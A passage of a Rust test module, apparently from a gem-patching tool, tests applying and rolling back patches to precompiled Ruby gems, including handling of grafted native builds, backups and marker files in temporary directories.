    /// and no network: a run that started a build would need the source
    /// gem and a Ruby, and has neither.
    async fn apply_offline(
        copy: &GemCopy,
        purl: &str,
        record: &HashMap<String, PatchFileInfo>,
        blobs: &Path,
    ) -> GemApplied {
        apply_offline_with(copy, purl, record, blobs, false, MismatchPolicy::Strict).await
    }

    async fn apply_offline_with(
        copy: &GemCopy,
        purl: &str,
        record: &HashMap<String, PatchFileInfo>,
        blobs: &Path,
        dry_run: bool,
        policy: MismatchPolicy,
    ) -> GemApplied {
        apply_gem_package_patch(
            crate::utils::repo_root::ReadScope::Workspace,
            purl,
            &copy.gem_dir,
            record,
            &PatchSources::blobs_only(blobs),
            dry_run,
            policy,
            &RubyEnv {
                cwd: copy.home.clone(),
                rebuild: true,
                offline: true,
                progress: None,
            },
            None,
        )
        .await
    }

    /// Which record brings a precompiled copy its compiled code: the one
    /// written for the copy's platform, when it replaces or adds a shared
    /// library.
    #[test]
    fn a_record_brings_its_build_when_it_is_the_platforms_and_holds_a_library() {
        let entry = info(&"c".repeat(64));
        let record = |keys: &[&str]| -> HashMap<String, PatchFileInfo> {
            keys.iter()
                .map(|key| (key.to_string(), entry.clone()))
                .collect()
        };
        let with_library = record(&["ext/a/a.c", "lib/a/3.4/a.so"]);
        let linux = "pkg:gem/a@1?platform=x86_64-linux-gnu";
        assert!(brings_own_build("x86_64-linux-gnu", linux, &with_library));
        // RubyGems spells the glibc platform with and without `-gnu`.
        assert!(brings_own_build("x86_64-linux", linux, &with_library));
        for library in [
            "lib/a.bundle",
            "lib/a/a.dll",
            "lib/liba.dylib",
            "lib/liba.so.1",
        ] {
            assert!(
                brings_own_build("x86_64-linux", linux, &record(&[library])),
                "{library}"
            );
        }
        // A source alone: no binary of the record was built from it.
        assert!(!brings_own_build(
            "x86_64-linux",
            linux,
            &record(&["ext/a/a.c"])
        ));
        assert!(!brings_own_build(
            "x86_64-linux",
            linux,
            &record(&["lib/a.rb"])
        ));
        // Another platform's record, and the ruby gem's.
        assert!(!brings_own_build("arm64-darwin", linux, &with_library));
        for ruby in ["pkg:gem/a@1", "pkg:gem/a@1?platform=ruby"] {
            assert!(
                !brings_own_build("x86_64-linux", ruby, &with_library),
                "{ruby}"
            );
        }
        // An entry that fixes a library's permissions alone brings no code.
        let mode_only: HashMap<String, PatchFileInfo> = [
            ("ext/a/a.c".to_string(), entry.clone()),
            (
                "lib/a/3.4/a.so".to_string(),
                PatchFileInfo {
                    before_hash: "d".repeat(64),
                    after_hash: "d".repeat(64),
                    mode: crate::manifest::schema::FileMode::parse("0755"),
                },
            ),
        ]
        .into();
        assert!(mode_only["lib/a/3.4/a.so"].is_permissions_only());
        assert!(!brings_own_build("x86_64-linux", linux, &mode_only));
    }

    /// The record of a precompiled copy's own platform, binaries included,
    /// is applied whole: no build is started (this run could not start
    /// one), nothing is backed up or marked, and the copy passes the
    /// native check on its files alone. The same files under the ruby
    /// gem's record are build inputs, as before.
    #[tokio::test]
    async fn a_platform_record_with_its_binaries_is_applied_without_a_build() {
        let tmp = tempfile::tempdir().unwrap();
        let copy = precompiled_gem(&tmp.path().join("gems-home"));
        let blobs = tmp.path().join("blobs");
        let (record, patched) = own_build_record(&blobs);
        let gem = InstalledGem::at(&copy.gem_dir).await;
        assert!(gem.scope(OWN_PURL, &record).inputs.is_empty());
        for ruby in ["pkg:gem/a@1", "pkg:gem/a@1?platform=ruby"] {
            assert_eq!(gem.scope(ruby, &record).inputs, ["ext/a/a.c"], "{ruby}");
            assert_eq!(
                gem.verify_native_build(ruby, &record).await,
                Err(NOT_REBUILT_REASON.to_string())
            );
        }
        // A record for the platform with the source alone is still built.
        let source_only: HashMap<String, PatchFileInfo> =
            [("ext/a/a.c".to_string(), record["ext/a/a.c"].clone())].into();
        assert_eq!(gem.scope(OWN_PURL, &source_only).inputs, ["ext/a/a.c"]);
        // So is one that leaves out the binary of a Ruby the gem ships one
        // for: that Ruby would go on loading the unpatched code.
        let mut one_ruby = record.clone();
        one_ruby.remove("lib/a/3.3/a.bundle").unwrap();
        assert_eq!(gem.scope(OWN_PURL, &one_ruby).inputs, ["ext/a/a.c"]);

        let applied = apply_offline(&copy, OWN_PURL, &record, &blobs).await;
        assert!(applied.result.success, "{:?}", applied.result.error);
        assert_eq!(applied.warning, None);
        assert_eq!(applied.caveat, None);
        for (file, after) in &patched {
            assert_eq!(
                &std::fs::read(copy.gem_dir.join(file)).unwrap(),
                after,
                "{file}"
            );
        }
        assert!(!copy.gem_dir.join(MARKER_FILE).exists());
        assert!(!copy.gem_dir.join(BACKUP_DIR).exists());
        assert_eq!(
            verify_native_build(&copy.gem_dir, OWN_PURL, &record).await,
            Ok(())
        );
        // Rollback undoes the record's files and has no build to restore.
        assert_eq!(
            rollback_files(&copy.gem_dir, OWN_PURL, &record).await,
            record
        );
        let env = RubyEnv {
            cwd: copy.home.clone(),
            rebuild: true,
            offline: true,
            progress: None,
        };
        assert_eq!(restore_original_build(&copy.gem_dir, &env).await, Ok(false));
    }

    /// The copy 5.2.0 left behind for such a record, as it made it: the
    /// prebuilt binary of the Ruby that ran `apply` backed up, the
    /// record's files written, a build of the source gem grafted over
    /// that Ruby's binary.
    fn copy_with_a_build_over_the_records_binary(
        tmp: &Path,
        record: &HashMap<String, PatchFileInfo>,
        patched: &[(&'static str, Vec<u8>)],
    ) -> GemCopy {
        let copy = precompiled_gem(&tmp.join("gems-home"));
        let staged = staged_build(&tmp.join("stage34"), &["a/a.bundle"], b"built by 3.4");
        let grafts = plan_graft(&copy, &probe_for(&copy, "3.4.10"), &staged).unwrap();
        assert!(back_up_prebuilt(&copy, &grafts, &[]).unwrap());
        for (file, after) in patched {
            std::fs::write(copy.gem_dir.join(file), after).unwrap();
        }
        // The scope 5.2.0 gave the record: its C source is a build input.
        let facts = SpecFacts::of(
            &std::fs::read_to_string(&copy.spec_path).unwrap(),
            &copy.full_name,
        );
        let scope = classify(&facts, record);
        assert_eq!(scope.inputs, ["ext/a/a.c"]);
        graft_binaries(&copy, &scope, record, &grafts).unwrap();
        assert_eq!(
            std::fs::read(copy.gem_dir.join("lib/a/3.4/a.bundle")).unwrap(),
            b"built by 3.4"
        );
        assert!(copy.gem_dir.join(MARKER_FILE).exists());
        copy
    }

    /// `apply` puts such a copy right: the build over the record's binary
    /// goes, the binary it replaced comes back, and the record is applied
    /// whole. Nothing of the earlier build is left.
    #[tokio::test]
    async fn a_build_over_the_records_own_binary_is_put_back_and_the_record_applied() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (record, patched) = own_build_record(&blobs);
        let copy = copy_with_a_build_over_the_records_binary(tmp.path(), &record, &patched);

        let applied = apply_offline(&copy, OWN_PURL, &record, &blobs).await;
        assert!(applied.result.success, "{:?}", applied.result.error);
        for (file, after) in &patched {
            assert_eq!(
                &std::fs::read(copy.gem_dir.join(file)).unwrap(),
                after,
                "{file}"
            );
        }
        assert!(!copy.gem_dir.join(MARKER_FILE).exists());
        assert!(!copy.gem_dir.join(BACKUP_DIR).exists());
        // A second run has nothing to put back and nothing to write.
        assert!(replaced_binaries(&copy, &record).await.unwrap().is_empty());
        let again = apply_offline(&copy, OWN_PURL, &record, &blobs).await;
        assert!(again.result.success, "{:?}", again.result.error);
        assert!(again.result.files_patched.is_empty());
    }

    /// `rollback` asks for the same: with the replaced binary back, every
    /// file of the record holds content the record knows.
    #[tokio::test]
    async fn rollback_puts_a_build_over_the_records_own_binary_back_first() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (record, patched) = own_build_record(&blobs);
        let copy = copy_with_a_build_over_the_records_binary(tmp.path(), &record, &patched);
        assert_eq!(
            put_back_replaced_build(&copy.gem_dir, OWN_PURL, &record, &blobs).await,
            Ok(true)
        );
        assert_eq!(
            std::fs::read(copy.gem_dir.join("lib/a/3.4/a.bundle")).unwrap(),
            PREBUILT
        );
        assert!(!copy.gem_dir.join(MARKER_FILE).exists());
        assert!(!copy.gem_dir.join(BACKUP_DIR).exists());
        // The ruby gem's record is built here: its build is not undone.
        let other =
            copy_with_a_build_over_the_records_binary(&tmp.path().join("other"), &record, &patched);
        assert_eq!(
            put_back_replaced_build(&other.gem_dir, "pkg:gem/a@1", &record, &blobs).await,
            Ok(false)
        );
        assert!(other.gem_dir.join(MARKER_FILE).exists());
    }

    const RUBY_PURL: &str = "pkg:gem/a@1?platform=ruby";

    /// The ruby gem's record of `a` 1: the C source the precompiled copy
    /// ships, a build input it does not hold, and one the patch adds, with
    /// the blobs of each side under `blobs`.
    fn ruby_build_record(blobs: &Path) -> HashMap<String, PatchFileInfo> {
        std::fs::create_dir_all(blobs).unwrap();
        let mut record = HashMap::new();
        let mut add = |file: &str, before: Option<&[u8]>, after: &[u8]| {
            let entry = PatchFileInfo {
                before_hash: before
                    .map(compute_git_sha256_from_bytes)
                    .unwrap_or_default(),
                after_hash: compute_git_sha256_from_bytes(after),
                mode: None,
            };
            std::fs::write(blobs.join(&entry.after_hash), after).unwrap();
            if let Some(before) = before {
                std::fs::write(blobs.join(&entry.before_hash), before).unwrap();
            }
            record.insert(file.to_string(), entry);
        };
        add("ext/a/a.c", Some(b"int a;"), b"int a = 1;");
        add("patches/0001-base.patch", Some(b"base"), b"base, fixed");
        add("patches/0100-new.patch", None, b"the fix");
        record
    }

    /// The precompiled copy as `apply` leaves it for the ruby gem's record
    /// `ruby`: that record's files written, the build inputs the copy did
    /// not hold among them, and a build of the source gem grafted over the
    /// binary of the Ruby that ran.
    fn copy_built_for_the_ruby_record(
        tmp: &Path,
        ruby: &HashMap<String, PatchFileInfo>,
    ) -> GemCopy {
        let copy = precompiled_gem(&tmp.join("gems-home"));
        let staged = staged_build(&tmp.join("stage34"), &["a/a.bundle"], b"built by 3.4");
        let grafts = plan_graft(&copy, &probe_for(&copy, "3.4.10"), &staged).unwrap();
        let absent = ["patches/0001-base.patch".to_string()];
        assert!(back_up_prebuilt(&copy, &grafts, &absent).unwrap());
        std::fs::create_dir_all(copy.gem_dir.join("patches")).unwrap();
        for (file, after) in [
            ("ext/a/a.c", &b"int a = 1;"[..]),
            ("patches/0001-base.patch", b"base, fixed"),
            ("patches/0100-new.patch", b"the fix"),
        ] {
            std::fs::write(copy.gem_dir.join(file), after).unwrap();
        }
        let facts = SpecFacts::of(
            &std::fs::read_to_string(&copy.spec_path).unwrap(),
            &copy.full_name,
        );
        let scope = classify(&facts, ruby);
        assert_eq!(scope.inputs.len(), 3, "{:?}", scope.inputs);
        graft_binaries(&copy, &scope, ruby, &grafts).unwrap();
        assert_build_kept(&copy);
        copy
    }

    async fn apply_beside(
        copy: &GemCopy,
        record: &HashMap<String, PatchFileInfo>,
        ruby: Option<&HashMap<String, PatchFileInfo>>,
        blobs: &Path,
        dry_run: bool,
    ) -> GemApplied {
        apply_gem_package_patch(
            crate::utils::repo_root::ReadScope::Workspace,
            OWN_PURL,
            &copy.gem_dir,
            record,
            &PatchSources::blobs_only(blobs),
            dry_run,
            MismatchPolicy::Strict,
            &RubyEnv {
                cwd: copy.home.clone(),
                rebuild: true,
                offline: true,
                progress: None,
            },
            ruby.map(|files| RubyRecord::new(RUBY_PURL, files)),
        )
        .await
    }

    /// Write `lib/a.rb` into `copy` as the ruby gem's record patched it
    /// and return that record's entry for it, with its patched blob under
    /// `blobs` and, for `with_before_blob`, its original one.
    fn ruby_only_file(copy: &GemCopy, blobs: &Path, with_before_blob: bool) -> PatchFileInfo {
        std::fs::write(copy.gem_dir.join("lib/a.rb"), b"rb, patched").unwrap();
        let entry = PatchFileInfo {
            before_hash: compute_git_sha256_from_bytes(b"rb"),
            after_hash: compute_git_sha256_from_bytes(b"rb, patched"),
            mode: None,
        };
        std::fs::write(blobs.join(&entry.after_hash), b"rb, patched").unwrap();
        if with_before_blob {
            std::fs::write(blobs.join(&entry.before_hash), b"rb").unwrap();
        }
        entry
    }

    /// The copy holds nothing the ruby gem's record or its build left.
    fn assert_ruby_record_undone(copy: &GemCopy) {
        assert!(!copy.gem_dir.join(MARKER_FILE).exists());
        assert!(!copy.gem_dir.join(BACKUP_DIR).exists());
        for added in ["patches/0001-base.patch", "patches/0100-new.patch"] {
            assert!(!copy.gem_dir.join(added).exists(), "{added}");
        }
    }

    /// Which record of a gem version is handed over as the ruby gem's.
    #[test]
    fn the_ruby_gems_record_is_found_beside_a_platform_record() {
        let files = HashMap::new();
        let records =
            |keys: &[&'static str]| -> Vec<(&'static str, &HashMap<String, PatchFileInfo>)> {
                keys.iter().map(|key| (*key, &files)).collect()
            };
        for ruby in ["pkg:gem/a@1", RUBY_PURL] {
            let found = RubyRecord::beside(OWN_PURL, records(&[OWN_PURL, ruby]));
            assert_eq!(found.map(|record| record.key), Some(ruby));
            // The ruby gem's record has none beside itself.
            assert!(RubyRecord::beside(ruby, records(&[OWN_PURL, ruby])).is_none());
        }
        let others = records(&[OWN_PURL, "pkg:gem/a@1?platform=x86_64-linux"]);
        assert!(RubyRecord::beside(OWN_PURL, others).is_none());
        // Of two, the first by purl, in whatever order they come.
        for both in [["pkg:gem/a@1", RUBY_PURL], [RUBY_PURL, "pkg:gem/a@1"]] {
            let found = RubyRecord::beside(OWN_PURL, records(&both));
            assert_eq!(found.map(|record| record.key), Some("pkg:gem/a@1"));
        }
    }

    #[tokio::test]
    async fn a_platform_build_is_not_attributed_to_an_uninstalled_source_patch() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (own, patched) = own_build_record(&blobs);
        let ruby = ruby_build_record(&blobs);
        for apply in [true, false] {
            let copy = copy_with_a_build_over_the_records_binary(
                &tmp.path().join(apply.to_string()),
                &own,
                &patched,
            );
            let source = RubyRecord::for_graft(
                &copy.gem_dir,
                OWN_PURL,
                [(OWN_PURL, &own), (RUBY_PURL, &ruby)],
            )
            .await;
            assert!(source.is_none());
            if apply {
                let result = apply_beside(&copy, &own, None, &blobs, false).await;
                assert!(result.result.success, "{:?}", result.result.error);
            } else {
                let result = rollback_record(&copy, &own, &blobs, false).await;
                assert!(result.success, "{:?}", result.error);
                assert!(result.files_rolled_back.iter().any(|file| file == GRAFTED));
            }
            assert!(!copy.gem_dir.join(MARKER_FILE).exists());
            assert!(!copy.gem_dir.join(BACKUP_DIR).exists());
        }
    }

    #[tokio::test]
    async fn an_earlier_platform_build_can_share_a_ruby_file_with_the_source_record() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (mut own, patched) = own_build_record(&blobs);
        let mut ruby = ruby_build_record(&blobs);
        for apply in [true, false] {
            let copy = copy_with_a_build_over_the_records_binary(
                &tmp.path().join(apply.to_string()),
                &own,
                &patched,
            );
            let shared = ruby_only_file(&copy, &blobs, true);
            own.insert("lib/a.rb".to_string(), shared.clone());
            ruby.insert("package/lib/a.rb".to_string(), shared);
            let source = RubyRecord::for_graft(
                &copy.gem_dir,
                OWN_PURL,
                [(OWN_PURL, &own), (RUBY_PURL, &ruby)],
            )
            .await;
            assert!(
                source.is_none(),
                "the platform record accounts for the Ruby file"
            );
            if apply {
                let result = apply_beside(&copy, &own, None, &blobs, false).await;
                assert!(result.result.success, "{:?}", result.result.error);
            } else {
                let result = rollback_record(&copy, &own, &blobs, false).await;
                assert!(result.success, "{:?}", result.error);
            }
            assert!(!copy.gem_dir.join(MARKER_FILE).exists());
            assert!(!copy.gem_dir.join(BACKUP_DIR).exists());
        }
    }

    // The platform and ruby records supply the same inputs and Ruby edit.
    // Only the graft and its backup distinguish the source build.
    async fn switch_shared_build(
        copy: &GemCopy,
        blobs: &Path,
        mut ruby: HashMap<String, PatchFileInfo>,
        apply: bool,
    ) {
        let (mut own, _) = own_build_record(blobs);
        ruby.insert("lib/a.rb".into(), ruby_only_file(copy, blobs, true));
        own.extend(ruby.clone());
        if let Some(added) = own.get_mut("patches/0001-base.patch") {
            added.before_hash.clear();
        }
        let dir = &copy.gem_dir;
        let records = [(OWN_PURL, &own), (RUBY_PURL, &ruby)];
        let source = RubyRecord::for_graft(dir, OWN_PURL, records).await;
        assert!(source.is_some_and(|r| r.key == RUBY_PURL && !r.ambiguous));
        for dry in [true, false] {
            if apply {
                let result = apply_beside(copy, &own, source.map(|r| r.files), blobs, dry).await;
                assert!(result.result.success, "{:?}", result.result.error);
            } else {
                let result = rollback_gem_patch(
                    crate::utils::repo_root::ReadScope::Workspace,
                    OWN_PURL,
                    dir,
                    &own,
                    blobs,
                    dry,
                    source,
                )
                .await;
                assert!(result.success, "{:?}", result.error);
            }
            if dry {
                assert_build_kept(copy);
            }
        }
        assert!(!dir.join(MARKER_FILE).exists());
        assert!(!dir.join(BACKUP_DIR).exists());
        let binary = &own[GRAFTED];
        let expected = if apply {
            &binary.after_hash
        } else {
            &binary.before_hash
        };
        assert_eq!(
            &compute_file_git_sha256_sync(&dir.join(GRAFTED)).unwrap(),
            expected
        );
    }

    #[tokio::test]
    async fn shared_files_preserve_the_undo_of_an_originally_absent_input() {
        for apply in [false, true] {
            let tmp = tempfile::tempdir().unwrap();
            let blobs = tmp.path().join("blobs");
            let ruby = ruby_build_record(&blobs);
            let copy = copy_built_for_the_ruby_record(tmp.path(), &ruby);
            switch_shared_build(&copy, &blobs, ruby, apply).await;
            assert_eq!(copy.gem_dir.join("patches/0001-base.patch").exists(), apply);
        }
    }

    #[tokio::test]
    async fn shared_files_preserve_the_undo_of_an_unlisted_library() {
        for apply in [true, false] {
            let tmp = tempfile::tempdir().unwrap();
            let blobs = tmp.path().join("blobs");
            let mut ruby = ruby_build_record(&blobs);
            ruby.retain(|file, _| file == "ext/a/a.c");
            let copy = precompiled_gem(tmp.path());
            let other = copy.gem_dir.join("lib/a/3.4/b.bundle");
            std::fs::write(&other, b"shipped").unwrap();
            let staged = staged_build(
                &tmp.path().join("stage"),
                &["a/a.bundle", "a/b.bundle"],
                b"built by 3.4",
            );
            let grafts = plan_graft(&copy, &probe_for(&copy, "3.4.10"), &staged).unwrap();
            back_up_prebuilt(&copy, &grafts, &[]).unwrap();
            std::fs::write(copy.gem_dir.join("ext/a/a.c"), b"int a = 1;").unwrap();
            let scope = InstalledGem::at(&copy.gem_dir)
                .await
                .scope(RUBY_PURL, &ruby);
            graft_binaries(&copy, &scope, &ruby, &grafts).unwrap();
            assert_eq!(std::fs::read(&other).unwrap(), b"built by 3.4");
            switch_shared_build(&copy, &blobs, ruby, apply).await;
            assert_eq!(std::fs::read(&other).unwrap(), b"shipped");
        }
    }

    #[tokio::test]
    async fn a_completed_platform_switch_is_not_blocked_by_a_stale_marker() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (old, patched) = own_build_record(&blobs);
        let mut ruby = ruby_build_record(&blobs);
        ruby.retain(|k, _| k == "ext/a/a.c");
        let mut own = old.clone();
        let newer = b"int a = 2;";
        let hash = compute_git_sha256_from_bytes(newer);
        std::fs::write(blobs.join(&hash), newer).unwrap();
        own.get_mut("ext/a/a.c").unwrap().after_hash = hash;
        for apply in [true, false] {
            let copy = copy_with_a_build_over_the_records_binary(
                &tmp.path().join(apply.to_string()),
                &old,
                &patched,
            );
            let dir = &copy.gem_dir;
            let records = [(OWN_PURL, &own), (RUBY_PURL, &ruby)];
            let source = RubyRecord::for_graft(dir, OWN_PURL, records).await.unwrap();
            // A hand edit must never count as a completed switch.
            std::fs::write(dir.join(GRAFTED), b"local edit").unwrap();
            assert!(RubyRecord::for_graft(dir, OWN_PURL, records)
                .await
                .is_some());
            for (path, bytes) in &patched {
                std::fs::write(dir.join(path), bytes).unwrap();
            }
            std::fs::write(dir.join("ext/a/a.c"), newer).unwrap();
            let saved = dir.join(BACKUP_DIR).join("lib").join(GRAFTED);
            // The backup can itself contain a previous platform patch.
            std::fs::copy(dir.join(GRAFTED), &saved).unwrap();
            note_absent_files(&dir.join(BACKUP_DIR), &["ext/added.h".into()]).unwrap();
            assert!(RubyRecord::for_graft(dir, OWN_PURL, records)
                .await
                .is_some());
            let mut info = read_backup_info(&dir.join(BACKUP_DIR)).unwrap();
            info.absent_files.clear();
            write_backup_info(&dir.join(BACKUP_DIR), &info).unwrap();
            assert!(RubyRecord::for_graft(dir, OWN_PURL, records)
                .await
                .is_none());
            // The caller may have selected the sibling before the switch.
            for dry in [true, false] {
                if apply {
                    let result = apply_beside(&copy, &own, Some(&ruby), &blobs, dry).await;
                    assert!(result.result.success, "{:?}", result.result.error);
                    assert_eq!(std::fs::read(dir.join("ext/a/a.c")).unwrap(), newer);
                } else {
                    let result = rollback_gem_patch(
                        crate::utils::repo_root::ReadScope::Workspace,
                        OWN_PURL,
                        dir,
                        &own,
                        &blobs,
                        dry,
                        Some(source),
                    )
                    .await;
                    assert!(result.success, "{:?}", result.error);
                    if !dry {
                        let env = RubyEnv {
                            cwd: copy.home.clone(),
                            rebuild: true,
                            offline: true,
                            progress: None,
                        };
                        assert_eq!(restore_original_build(dir, &env).await, Ok(false));
                        assert_eq!(std::fs::read(dir.join(GRAFTED)).unwrap(), PREBUILT);
                    }
                }
                if dry {
                    assert!(dir.join(MARKER_FILE).exists());
                    assert!(dir.join(BACKUP_DIR).exists());
                }
            }
        }
    }

    #[tokio::test]
    async fn a_platform_patch_without_libraries_rolls_back_its_own_source_build() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (mut files, mut patched) = own_build_record(&blobs);
        files.retain(|file, _| file == "ext/a/a.c");
        patched.retain(|(file, _)| *file == "ext/a/a.c");
        let copy = copy_with_a_build_over_the_records_binary(tmp.path(), &files, &patched);
        let records = [(RUBY_PURL, &files), (OWN_PURL, &files)];
        assert!(RubyRecord::for_graft(&copy.gem_dir, OWN_PURL, records)
            .await
            .is_none());
        let rolled = rollback_gem_patch(
            crate::utils::repo_root::ReadScope::Workspace,
            OWN_PURL,
            &copy.gem_dir,
            &files,
            &blobs,
            false,
            Some(RubyRecord::new(RUBY_PURL, &files)),
        )
        .await;
        assert!(rolled.success, "{:?}", rolled.error);
        let env = RubyEnv {
            cwd: copy.home.clone(),
            rebuild: true,
            offline: true,
            progress: None,
        };
        assert_eq!(restore_original_build(&copy.gem_dir, &env).await, Ok(true));
        assert_eq!(
            std::fs::read(copy.gem_dir.join("ext/a/a.c")).unwrap(),
            b"int a;"
        );
        assert_eq!(
            std::fs::read(copy.gem_dir.join("lib/a/3.4/a.bundle")).unwrap(),
            PREBUILT
        );
    }

    #[tokio::test]
    async fn matching_native_inputs_need_one_record_covering_all_the_installed_changes() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (own, _) = own_build_record(&blobs);
        let mut ruby = ruby_build_record(&blobs);
        let mut other = ruby.clone();
        let copy = copy_built_for_the_ruby_record(tmp.path(), &ruby);
        let extra = ruby_only_file(&copy, &blobs, true);
        ruby.insert("lib/a.rb".into(), extra.clone());
        let plain = "pkg:gem/a@1";
        for records in [
            [(plain, &other), (RUBY_PURL, &ruby), (OWN_PURL, &own)],
            [(OWN_PURL, &own), (RUBY_PURL, &ruby), (plain, &other)],
        ] {
            let selected = RubyRecord::for_graft(&copy.gem_dir, OWN_PURL, records)
                .await
                .unwrap();
            assert_eq!(selected.key, RUBY_PURL);
            assert!(!selected.ambiguous);
        }
        // A local edit to the only distinguishing file cannot safely
        // identify its owner. The shorter record must not win by default.
        std::fs::write(copy.gem_dir.join("lib/a.rb"), b"local edit").unwrap();
        let records = [(plain, &other), (RUBY_PURL, &ruby), (OWN_PURL, &own)];
        assert!(
            RubyRecord::for_graft(&copy.gem_dir, OWN_PURL, records)
                .await
                .unwrap()
                .ambiguous
        );
        std::fs::write(copy.gem_dir.join("lib/a.rb"), b"rb, patched").unwrap();
        other.insert("lib/b.rb".into(), extra);
        std::fs::write(copy.gem_dir.join("lib/b.rb"), b"rb, patched").unwrap();
        let records = [(plain, &other), (RUBY_PURL, &ruby), (OWN_PURL, &own)];
        let source = RubyRecord::for_graft(&copy.gem_dir, OWN_PURL, records)
            .await
            .unwrap();
        assert!(source.ambiguous);
        let rolled = rollback_gem_patch(
            crate::utils::repo_root::ReadScope::Workspace,
            OWN_PURL,
            &copy.gem_dir,
            &own,
            &blobs,
            false,
            Some(source),
        )
        .await;
        assert!(!rolled.success);
        assert_build_kept(&copy);
    }

    #[tokio::test]
    async fn the_marker_identifies_the_source_record_and_just_its_needed_originals() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (own, _) = own_build_record(&blobs);
        let mut ruby = ruby_build_record(&blobs);
        let copy = copy_built_for_the_ruby_record(tmp.path(), &ruby);
        let original = ruby_only_file(&copy, &blobs, false);
        ruby.insert("lib/a.rb".to_string(), original.clone());
        let mut other = ruby.clone();
        other.get_mut("ext/a/a.c").unwrap().after_hash = "e".repeat(64);
        // Neither an identical shared source nor an input the copy never
        // shipped needs its before blob to undo the source record.
        for file in ["ext/a/a.c", "patches/0001-base.patch"] {
            std::fs::remove_file(blobs.join(&ruby[file].before_hash)).unwrap();
        }
        for records in [
            [("pkg:gem/a@1", &other), (RUBY_PURL, &ruby)],
            [(RUBY_PURL, &ruby), ("pkg:gem/a@1", &other)],
        ] {
            let source = RubyRecord::for_graft(&copy.gem_dir, OWN_PURL, records)
                .await
                .unwrap();
            assert_eq!(source.key, RUBY_PURL);
            for toward in [UndoFor::Apply, UndoFor::Rollback] {
                let missing = source
                    .missing_before_blobs(&copy.gem_dir, OWN_PURL, &own, &blobs, toward)
                    .await;
                assert_eq!(missing, [original.before_hash.clone()]);
            }
        }
        std::fs::write(blobs.join(&original.before_hash), b"rb").unwrap();
        let applied = apply_beside(&copy, &own, Some(&ruby), &blobs, false).await;
        assert!(applied.result.success, "{:?}", applied.result.error);
        assert_eq!(std::fs::read(copy.gem_dir.join("lib/a.rb")).unwrap(), b"rb");
        assert_ruby_record_undone(&copy);
    }

    #[tokio::test]
    async fn an_unlisted_graft_and_known_patched_backup_still_identify_the_platform() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (mut own, _) = own_build_record(&blobs);
        let ruby = ruby_build_record(&blobs);
        let copy = copy_built_for_the_ruby_record(tmp.path(), &ruby);
        std::fs::remove_file(copy.gem_dir.join("lib/a/3.3/a.bundle")).unwrap();
        own.retain(|file, _| file == GRAFTED);
        let backup = copy.gem_dir.join(BACKUP_DIR);
        let mut info = read_backup_info(&backup).unwrap();
        let mut marker = read_marker_sync(&copy.gem_dir).unwrap();
        let other = "lib/a/3.4/b.bundle";
        info.lib_files.push(other.to_owned());
        std::fs::write(copy.gem_dir.join(other), b"second build").unwrap();
        std::fs::write(backup.join("lib").join(other), b"shipped").unwrap();
        write_backup_info(&backup, &info).unwrap();
        marker.lib_artifacts.insert(
            other.to_owned(),
            compute_git_sha256_from_bytes(b"second build"),
        );
        marker.sources.remove("patches/0100-new.patch");
        write_marker(&copy, &marker).unwrap();
        let both = [(RUBY_PURL, &ruby), (OWN_PURL, &own)];
        let select = || crate::patch::apply::select_installed_variants(&copy.gem_dir, &both);
        assert_eq!(select().await, [1]);
        std::fs::copy(
            blobs.join(&own[GRAFTED].after_hash),
            backup.join("lib").join(GRAFTED),
        )
        .unwrap();
        assert_eq!(select().await, [1]);
        let source = RubyRecord::new(RUBY_PURL, &ruby);
        assert!(
            ruby_build_plan(&copy, &copy.gem_dir, &own, source, UndoFor::Rollback)
                .await
                .is_none()
        );
        let applied = apply_beside(&copy, &own, Some(&ruby), &blobs, false).await;
        assert!(applied.result.success, "{:?}", applied.result.error);
        assert_eq!(std::fs::read(copy.gem_dir.join(other)).unwrap(), b"shipped");
        assert_ruby_record_undone(&copy);
    }

    #[tokio::test]
    async fn a_backup_without_a_readable_marker_does_not_authorize_replacing_local_bytes() {
        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (own, patched) = own_build_record(&blobs);
        for broken in [true, false] {
            let copy = copy_with_a_build_over_the_records_binary(
                &tmp.path().join(broken.to_string()),
                &own,
                &patched,
            );
            let marker = copy.gem_dir.join(MARKER_FILE);
            if broken {
                std::fs::write(marker, b"truncated").unwrap();
            } else {
                std::fs::remove_file(marker).unwrap();
            }
            let path = copy.gem_dir.join(GRAFTED);
            std::fs::write(&path, b"local binary").unwrap();
            let result = apply_offline(&copy, OWN_PURL, &own, &blobs).await.result;
            assert!(!result.success);
            let why = result.error.unwrap();
            assert!(
                why.contains("cannot be verified") && why.contains("Save any local changes"),
                "{why}"
            );
            assert_eq!(
                put_back_replaced_build(&copy.gem_dir, OWN_PURL, &own, &blobs).await,
                Ok(false)
            );
            assert_eq!(std::fs::read(&path).unwrap(), b"local binary");
            assert!(copy.gem_dir.join(BACKUP_DIR).exists());
        }
    }

    #[tokio::test]
    async fn a_verified_build_identifies_its_platform_when_the_binary_is_the_only_changed_file() {
        use crate::patch::apply::select_installed_variants;

        let tmp = tempfile::tempdir().unwrap();
        let blobs = tmp.path().join("blobs");
        let (mut own, _) = own_build_record(&blobs);
        let ruby = ruby_build_record(&blobs);
        let copy = copy_built_for_the_ruby_record(tmp.path(), &ruby);
        std::fs::remove_file(copy.gem_dir.join("lib/a/3.3/a.bundle")).unwrap();
        own.retain(|file, _| file == GRAFTED);
        let both = [(RUBY_PURL, &ruby), (OWN_PURL, &own)];
        assert_eq!(select_installed_variants(&copy.gem_dir, &both).await, [1]);
        let backup = copy.gem_dir.join(BACKUP_DIR).join("lib").join(GRAFTED);
        std::fs::write(&backup, b"another prebuild").unwrap();
        assert_eq!(select_installed_variants(&copy.gem_dir, &both).await, [0]);
        std::fs::write(&backup, PREBUILT).unwrap();
        std::fs::write(copy.gem_dir.join(GRAFTED), b"locally changed").unwrap();
